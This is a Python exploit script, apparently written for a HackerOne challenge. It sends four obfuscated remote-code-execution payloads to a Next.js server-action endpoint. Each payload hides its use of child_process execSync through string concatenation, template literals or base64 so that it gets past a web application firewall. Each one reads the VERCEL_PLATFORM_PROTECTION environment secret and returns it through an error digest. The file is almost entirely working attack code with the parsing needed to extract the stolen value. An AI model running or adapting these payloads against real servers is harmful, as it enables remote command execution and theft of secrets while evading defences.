#!/usr/bin/env python3
"""
React2Shell WAF Bypass Payloads
Based on official GitHub repository with proven bypasses
"""

import requests
import re

def bypass_string_concatenation(url):
    """
    WAF Bypass via String Concatenation & Encoding
    """
    print("\n[*] Method 1: String Concatenation Bypass")
    
    boundary = "----WebKitFormBoundaryD5fG8hJ3kL6mN9pQ"
    
    # Obfuscated payload to extract VERCEL_PLATFORM_PROTECTION
    payload = """{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"var c='child'+'_'+'pro'+'cess';var e='exec'+'Sync';var cp=process['main'+'Module']['require'](c);var cmd='echo $VERCEL'+'_PLATFORM'+'_PROTECTION';var res=cp[e](cmd)['to'+'String']();throw Object['assign'](new Error('NEXT'+'_'+'REDIRECT'),{digest:res});","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}"""
    
    body = f"""------{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
{payload}\r
------{boundary}\r
Content-Disposition: form-data; name="1"\r
\r
"$@0"\r
------{boundary}\r
Content-Disposition: form-data; name="2"\r
\r
[]\r
------{boundary}--\r
"""
    
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Next-Action': 'x',
        'X-Nextjs-Request-Id': 'm9x4k7p2',
        'Content-Type': f'multipart/form-data; boundary={boundary}',
        'X-Nextjs-Html-Request-Id': 'R8tY5uI2oP6aS3dF',
    }
    
    try:
        r = requests.post(url, headers=headers, data=body, timeout=15)
        print(f"Status: {r.status_code}")
        
        if 'digest' in r.text:
            match = re.search(r'"digest"\s*:\s*"([^"]+)"', r.text)
            if match:
                print(f"\n[!!!] SUCCESS! VERCEL_PLATFORM_PROTECTION = {match.group(1)}")
                return True
        
        if r.status_code != 403:
            print(f"Response: {r.text[:300]}")
            
    except Exception as e:
        print(f"Error: {e}")
    
    return False


def bypass_template_literals(url):
    """
    WAF Bypass via Unicode Escaping & Template Literals
    """
    print("\n[*] Method 2: Template Literals Bypass")
    
    boundary = "----WebKitFormBoundaryH9jK2mP5qR8vX3zC"
    
    payload = """{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"var a=process[`main${''}Module`][`req${''}uire`](`child${'_'}process`);var b=a[`exe${''}cSync`](`echo $VERCEL${'_'}PLATFORM${'_'}PROTECTION`);var c=b[`toS${''}tring`]();throw Object[`ass${''}ign`](new Error(`NEXT${'_'}REDIRECT`),{digest:c});","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}"""
    
    body = f"""------{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
{payload}\r
------{boundary}\r
Content-Disposition: form-data; name="1"\r
\r
"$@0"\r
------{boundary}\r
Content-Disposition: form-data; name="2"\r
\r
[]\r
------{boundary}--\r
"""
    
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Next-Action': 'x',
        'X-Nextjs-Request-Id': 'q8w2e5r7',
        'Content-Type': f'multipart/form-data; boundary={boundary}',
        'X-Nextjs-Html-Request-Id': 'L4kJ7hG9fD2sA6zX',
    }
    
    try:
        r = requests.post(url, headers=headers, data=body, timeout=15)
        print(f"Status: {r.status_code}")
        
        if 'digest' in r.text:
            match = re.search(r'"digest"\s*:\s*"([^"]+)"', r.text)
            if match:
                print(f"\n[!!!] SUCCESS! VERCEL_PLATFORM_PROTECTION = {match.group(1)}")
                return True
                
        if r.status_code != 403:
            print(f"Response: {r.text[:300]}")
            
    except Exception as e:
        print(f"Error: {e}")
    
    return False


def bypass_base64(url):
    """
    WAF Bypass via Base64 Encoding
    """
    print("\n[*] Method 3: Base64 Encoding Bypass")
    
    boundary = "----WebKitFormBoundaryP6oI9uY2tR5eW8qA"
    
    # Base64 encoded strings:
    # 'child_process' = Y2hpbGRfcHJvY2Vzcw==
    # 'echo $VERCEL_PLATFORM_PROTECTION' = ZWNobyAkVkVSQ0VMX1BMQVRGT1JNX1BST1RFQ1RJT04=
    # 'NEXT_REDIRECT' = TkVYVF9SRURJUkVDVA==
    
    payload = """{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"var B=Buffer['from'];var s=B('Y2hpbGRfcHJvY2Vzcw==','base64')['toString']();var cp=process['mainModule']['require'](s);var cmd=B('ZWNobyAkVkVSQ0VMX1BMQVRGT1JNX1BST1RFQ1RJT04=','base64')['toString']();var res=cp['execSync'](cmd)['toString']();throw Object['assign'](new Error(B('TkVYVF9SRURJUkVDVA==','base64')['toString']()),{digest:res});","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}"""
    
    body = f"""------{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
{payload}\r
------{boundary}\r
Content-Disposition: form-data; name="1"\r
\r
"$@0"\r
------{boundary}\r
Content-Disposition: form-data; name="2"\r
\r
[]\r
------{boundary}--\r
"""
    
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Next-Action': 'x',
        'X-Nextjs-Request-Id': 'z5x8c3v6',
        'Content-Type': f'multipart/form-data; boundary={boundary}',
        'X-Nextjs-Html-Request-Id': 'M3nB6vC9xZ4wE7rT',
    }
    
    try:
        r = requests.post(url, headers=headers, data=body, timeout=15)
        print(f"Status: {r.status_code}")
        
        if 'digest' in r.text:
            match = re.search(r'"digest"\s*:\s*"([^"]+)"', r.text)
            if match:
                print(f"\n[!!!] SUCCESS! VERCEL_PLATFORM_PROTECTION = {match.group(1)}")
                return True
                
        if r.status_code != 403:
            print(f"Response: {r.text[:300]}")
            
    except Exception as e:
        print(f"Error: {e}")
    
    return False


def bypass_printenv(url):
    """
    Try using printenv instead of echo
    """
    print("\n[*] Method 4: Using printenv Command")
    
    boundary = "----WebKitFormBoundaryD5fG8hJ3kL6mN9pQ"
    
    payload = """{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"var c='child'+'_'+'pro'+'cess';var e='exec'+'Sync';var cp=process['main'+'Module']['require'](c);var cmd='print'+'env VERCEL'+'_PLATFORM'+'_PROTECTION';var res=cp[e](cmd)['to'+'String']();throw Object['assign'](new Error('NEXT'+'_'+'REDIRECT'),{digest:res});","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}"""
    
    body = f"""------{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
{payload}\r
------{boundary}\r
Content-Disposition: form-data; name="1"\r
\r
"$@0"\r
------{boundary}\r
Content-Disposition: form-data; name="2"\r
\r
[]\r
------{boundary}--\r
"""
    
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Next-Action': 'x',
        'X-Nextjs-Request-Id': 'm9x4k7p2',
        'Content-Type': f'multipart/form-data; boundary={boundary}',
        'X-Nextjs-Html-Request-Id': 'R8tY5uI2oP6aS3dF',
    }
    
    try:
        r = requests.post(url, headers=headers, data=body, timeout=15)
        print(f"Status: {r.status_code}")
        
        if 'digest' in r.text:
            match = re.search(r'"digest"\s*:\s*"([^"]+)"', r.text)
            if match:
                print(f"\n[!!!] SUCCESS! VERCEL_PLATFORM_PROTECTION = {match.group(1)}")
                return True
                
        if r.status_code != 403:
            print(f"Response: {r.text[:300]}")
            
    except Exception as e:
        print(f"Error: {e}")
    
    return False


def main():
    target = "https://nextjs-cve-hackerone.vercel.app"
    
    print("""
╔══════════════════════════════════════════════════════════╗
║  React2Shell WAF Bypass Payloads                         ║
║  Based on Official GitHub Repository                     ║
║  https://github.com/*/react2shell-payloads               ║
╚══════════════════════════════════════════════════════════╝
    """)
    
    print(f"Target: {target}")
    print("\nTrying proven WAF bypass techniques...\n")
    print("="*60)
    
    methods = [
        bypass_string_concatenation,
        bypass_template_literals,
        bypass_base64,
        bypass_printenv,
    ]
    
    for method in methods:
        if method(target):
            print("\n" + "="*60)
            print("[!!!] EXPLOITATION SUCCESSFUL!")
            print("[!!!] Submit this value to HackerOne!")
            print("="*60)
            return
    
    print("\n" + "="*60)
    print("All bypass attempts complete")
    print("Check responses above for any interesting behavior")
    print("="*60)


if __name__ == "__main__":
    main()
